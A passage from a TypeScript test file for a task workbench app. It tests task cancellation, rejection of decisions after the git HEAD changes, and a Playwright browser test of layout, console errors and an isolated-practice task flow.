      const cancelResult = await fx.taskService.cancel(cancelTask.task.taskId, { reason: "反例测试确认取消" });
      assert.equal(cancelResult.task.status, "cancelled");
      assert.equal(cancelResult.task.controls.canResume, false);

      // E. Live HEAD drift blocks decide with project_head_changed
      const driftPreview = await fx.taskService.preview({ ...baseReq, title: "基线漂移反例" });
      const driftTask = await fx.taskService.create(
        makeCreatePayload(driftPreview, { ...baseReq, title: "基线漂移反例" }),
        "v03c-counter-drift-0006",
      );
      await fx.taskService.waitForTask(driftTask.task.taskId);
      const driftPending = fx.reviewService.getReview(driftTask.task.taskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(driftPending !== undefined);
      await writeFile(path.join(fx.repoDir, "README.md"), "# drifted commit\n", "utf8");
      git(fx.repoDir, "add", "README.md");
      git(fx.repoDir, "commit", "-m", "drift head after task freeze");
      await assert.rejects(
        () => fx.taskService.decide(driftTask.task.taskId, driftPending.decisionId, { option: "url_only", autoResume: false }),
        (error: unknown) => error instanceof WorkbenchTaskError && error.statusCode === 409 && error.code === "project_head_changed",
      );
    } finally {
      await fx.close();
    }
  });

  it("P1-6 + P2-2 + P3: serves /favicon.ico without 404, zero ignored console/resource errors, 1440px 3-col vs 390px 1-col layout, and UI isolated E2E", async (t) => {
    const webDistDir = path.join(REPO_ROOT, "web", "dist");
    if (!existsSync(path.join(webDistDir, "index.html"))) {
      t.skip("web/dist 未构建，跳过浏览器 UI 布局测试。");
      return;
    }
    const browser = await launchBrowser(t);
    if (browser === null) return;
    const fx = await createFixture();
    fx.stateStore.close();
    fx.roleStore.close();
    fx.projectStore.close();
    let context: BrowserContext | null = null;
    const runtimeErrors: string[] = [];
    const httpErrors: string[] = [];
    try {
      const cdp = await browser.newBrowserCDPSession();
      const command = await cdp.send("Browser.getBrowserCommandLine");
      await cdp.detach();
      assert.ok(!command.arguments.some((arg) => arg.split("=")[0] === "--no-sandbox"));
      const server = await startWorkbenchServer({
        port: 0,
        dbPath: fx.db,
        evidenceBaseDir: fx.evidenceDir,
        webDistDir,
        quiet: true,
      });
      try {
        const favRes = await fetch(`${server.url}/favicon.ico`);
        assert.equal(favRes.status, 204, "/favicon.ico must return 204 instead of 404");

        context = await browser.newContext({ viewport: { width: 1440, height: 980 } });
        const page: Page = await context.newPage();
        page.on("pageerror", (error) => runtimeErrors.push(`pageerror: ${error.message}`));
        page.on("console", (msg) => {
          // P1-6: Do NOT ignore any resource or console error
          if (msg.type() === "error") {
            runtimeErrors.push(`console: ${msg.text()}`);
          }
        });
        page.on("response", (resp) => {
          if (resp.status() >= 400) {
            httpErrors.push(`${String(resp.status())} ${resp.url()}`);
          }
        });

        const saveShot = async (name: string): Promise<void> => {
          const dir = UPDATE_SCREENSHOTS ? V03C_SHOTS : path.join(fx.tmp, "v03c-ui-shots");
          await mkdir(dir, { recursive: true });
          await page.evaluate(() => window.scrollTo(0, 0));
          await page.screenshot({ path: path.join(dir, name), fullPage: true });
        };

        await page.goto(server.url, { waitUntil: "domcontentloaded", timeout: 15_000 });
        await page.locator(".summary-grid").waitFor({ timeout: 15_000 });

        const desktopCols = await page.locator(".summary-grid").evaluate((el) =>
          getComputedStyle(el).gridTemplateColumns.trim().split(/\s+/).filter(Boolean).length,
        );
        assert.equal(desktopCols, 3, "Desktop 1440px .summary-grid must render 3 columns");
        const desktopOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
        assert.ok(desktopOverflow <= 1, `Desktop overflow: ${String(desktopOverflow)}px`);

        await page.setViewportSize({ width: 390, height: 844 });
        const narrowCols = await page.locator(".summary-grid").evaluate((el) =>
          getComputedStyle(el).gridTemplateColumns.trim().split(/\s+/).filter(Boolean).length,
        );
        assert.equal(narrowCols, 1, "Narrow 390px .summary-grid must collapse to 1 column (P3 fix)");
        const narrowOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
        assert.ok(narrowOverflow <= 1, `390px overflow: ${String(narrowOverflow)}px`);
        await saveShot("mobile-390-summary-grid.png");

        await page.setViewportSize({ width: 1440, height: 980 });
        await page.getByRole("button", { name: "＋ 新建离线任务" }).click();
        await assert.rejects(previewIsolatedPractice(page), /仅允许在隔离项目演练中/);
        await page.locator("#task-execution-mode").selectOption(V03C_EXECUTION_MODE);
        await page.locator("#task-title").fill("FeedRelay 投递记录只看结果不确定筛选");
        await page.locator("#task-requirement").fill(FEEDRELAY_REQUIREMENT);
        const budget = page.locator("#budget-accept-count-time");
        assert.equal(await budget.isChecked(), false);
        await page.getByRole("button", { name: "检查项目、配置与预算" }).click();
        await page.locator(".preview-panel .blockers").waitFor({ timeout: 15_000 });
        assert.match(await page.locator(".preview-panel .blockers").innerText(), /count_and_time_acceptance_required/);
        const confirm = page.locator(".confirm-check input[type='checkbox']");
        assert.equal(await confirm.isDisabled(), true);
        await page.locator("#task-constraints").fill("仅允许修改 web/**。仅允许修改 test/**。");
        await assert.rejects(previewIsolatedPractice(page), { message: "隔离演练预览被阻断（isolated_constraints_invalid）。" });
        assert.equal(await confirm.isDisabled(), true);
        await page.locator("#task-constraints").fill("");
        await budget.uncheck();
        await previewIsolatedPractice(page);
        assert.equal(await budget.isChecked(), true);
        assert.equal(await confirm.isChecked(), false);
        await confirm.check();
        await page.getByRole("button", { name: "确认并启动隔离项目演练" }).click();

        await page.locator('[data-testid="pending-decision-card"]').waitFor({ timeout: 30_000 });
        await page.locator('[data-testid="submit-decision-btn"]').click();
        await page.waitForFunction(() => {
          const btn = document.querySelector('[data-testid="resume-task-btn"]') as HTMLButtonElement | null;
          return btn !== null && !btn.disabled;
        }, undefined, { timeout: 15_000 });
        await page.locator('[data-testid="resume-task-btn"]').click();

        await page.waitForFunction(
          () => document.querySelector(".task-detail")?.textContent?.includes("隔离项目本地待推送预览就绪") ?? false,
          undefined,
          { timeout: 60_000 },
        );
        await page.getByRole("tab", { name: "交付摘要与提交建议" }).click();
        await page.locator('[data-testid="review-delivery-summary"]').waitFor({ timeout: 15_000 });
        const deliveryText = await page.locator('[data-testid="review-delivery-summary"]').innerText();
        assert.match(deliveryText, /feat: 支持筛选结果不确定的投递记录/);
        assert.match(deliveryText, /soloforge\//);
        assert.match(deliveryText, /realDeliveryAuthorized/);
        const checkResult = async (): Promise<void> => {
          const result = page.locator(".task-detail .result-box");
          assert.equal(await result.locator("strong").innerText(), "隔离项目本地待推送预览就绪");
          const text = await result.locator("p").innerText();
          assert.match(text, /隔离项目演练.*离线角色.*受控副本/);
          assert.match(text, /未执行目标仓库脚本.*未授权真实交付/);
          assert.doesNotMatch(text, /固定样例/);
        };
        await checkResult();
        await saveShot("desktop-1440-delivery-summary.png");

        await page.setViewportSize({ width: 390, height: 844 });
        const deliveryNarrowOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
        assert.ok(deliveryNarrowOverflow <= 1, `390px delivery overflow: ${String(deliveryNarrowOverflow)}px`);
        await checkResult();
        await saveShot("mobile-390-delivery-summary.png");
        assert.deepEqual(runtimeErrors, [], `Browser runtime/console errors: ${runtimeErrors.join(" | ")}`);
        assert.deepEqual(httpErrors, [], `HTTP >=400 errors: ${httpErrors.join(" | ")}`);
      } finally {
        await context?.close();
        await server.close();
      }
    } finally {
      await browser.close();
      await rm(fx.tmp, { recursive: true, force: true });
    }
  });
});
